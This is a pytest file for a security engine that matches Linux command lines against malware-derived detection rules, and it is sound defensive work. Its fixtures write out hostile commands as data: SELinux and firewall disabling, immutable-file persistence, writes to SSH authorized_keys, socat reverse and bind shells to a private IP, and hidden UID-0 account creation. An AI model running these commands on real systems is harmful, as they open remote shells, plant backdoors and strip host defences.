"""Branch and false-positive guards for the family-grounded command rules.

Each rule maps to behaviors reported for real Linux malware families (perfctl,
Ebury/Kobalos, XorDdos, backdoor accounts) but is a bounded argv recognizer, not
a verdict. Metadata-only fixtures: none of these command lines are executed.
"""

import pytest

from .test_command_line import engine, observation


def _rules_for(argv: list[str], executable: str | None = None) -> set[str]:
    event = observation(argv, executable=executable)
    return {result.rule_id for result in engine().evaluate(event)}


@pytest.mark.parametrize(
    ("argv", "matches"),
    [
        (["setenforce", "0"], True),
        (["setenforce", "Permissive"], True),
        (["setenforce", "permissive"], True),
        (["setenforce", "1"], False),
        (["setenforce", "Enforcing"], False),
        (["setenforce"], False),
        (["setenforce", "0", "extra"], False),
    ],
)
def test_selinux_disable(argv: list[str], matches: bool) -> None:
    assert ("SELINUX_ENFORCE_DISABLE_V1" in _rules_for(argv)) is matches


@pytest.mark.parametrize(
    ("argv", "matches"),
    [
        (["ufw", "disable"], True),
        (["ufw", "enable"], False),
        (["ufw", "status"], False),
        (["iptables", "-P", "INPUT", "ACCEPT"], True),
        (["ip6tables", "-P", "FORWARD", "ACCEPT"], True),
        (["iptables", "-P", "INPUT", "DROP"], False),
        (["iptables", "-P", "OUTPUT", "ACCEPT"], False),
        (["iptables", "-F"], False),
        (["iptables", "-L"], False),
    ],
)
def test_firewall_disable(argv: list[str], matches: bool) -> None:
    assert ("FIREWALL_DISABLE_V1" in _rules_for(argv)) is matches


@pytest.mark.parametrize(
    ("argv", "matches"),
    [
        (["chattr", "+i", "/usr/local/bin/agent"], True),
        (["chattr", "-R", "+i", "/var/lib/data"], True),
        (["chattr", "+ai", "/etc/rc.local"], True),
        (["chattr", "-i", "/usr/local/bin/agent"], False),
        (["chattr", "+a", "/var/log/app.log"], False),
        (["chattr", "+i"], False),
        (["lsattr", "/usr/local/bin/agent"], False),
    ],
)
def test_immutable_set(argv: list[str], matches: bool) -> None:
    assert ("FILE_IMMUTABLE_SET_V1" in _rules_for(argv)) is matches


@pytest.mark.parametrize(
    ("argv", "matches"),
    [
        (["sh", "-c", "echo KEY >> /root/.ssh/authorized_keys"], True),
        (["sh", "-c", "printf KEY > /home/operator/.ssh/authorized_keys2"], True),
        (["tee", "-a", "/home/operator/.ssh/authorized_keys"], True),
        (["sh", "-c", "cat /root/.ssh/authorized_keys"], False),
        (["sh", "-c", "echo data >> /tmp/authorized_keys"], False),
        (["tee", "/home/operator/.ssh/authorized_keys"], False),
        (["sh", "-c", "echo note >> /root/.ssh/known_hosts"], False),
    ],
)
def test_authorized_key_write(argv: list[str], matches: bool) -> None:
    executable = None if argv[0] not in {"sh", "tee"} else f"/usr/bin/{argv[0]}"
    assert ("SSH_AUTHORIZED_KEYS_WRITE_V1" in _rules_for(argv, executable)) is matches


@pytest.mark.parametrize(
    ("argv", "matches"),
    [
        (["socat", "TCP:10.0.0.1:4444", "EXEC:/bin/bash"], True),
        (["socat", "TCP4:h:4444", "EXEC:'bash -li',pty,stderr,setsid"], True),
        (["socat", "TCP-LISTEN:4444,reuseaddr", "EXEC:/bin/sh"], True),
        (["socat", "OPENSSL:h:4444", "SYSTEM:/bin/bash"], True),
        (["socat", "TCP:10.0.0.1:4444", "-"], False),
        (["socat", "TCP:h:80", "EXEC:/usr/bin/python3"], False),
        (["socat", "FILE:/tmp/a", "EXEC:/bin/bash"], False),
        (["socat", "-V"], False),
    ],
)
def test_socat_shell(argv: list[str], matches: bool) -> None:
    assert ("SOCAT_SHELL_V1" in _rules_for(argv)) is matches


@pytest.mark.parametrize(
    ("argv", "matches"),
    [
        (["useradd", "-o", "-u", "0", "-g", "0", "support"], True),
        (["usermod", "-o", "-u", "0", "victim"], True),
        (["useradd", "--non-unique", "--uid=0", "support"], True),
        (["useradd", "-u", "0", "root"], False),
        (["useradd", "-o", "-u", "1001", "bob"], False),
        (["useradd", "-m", "-s", "/bin/bash", "alice"], False),
        (["userdel", "support"], False),
    ],
)
def test_root_user_add(argv: list[str], matches: bool) -> None:
    assert ("ROOT_USER_ADD_V1" in _rules_for(argv)) is matches
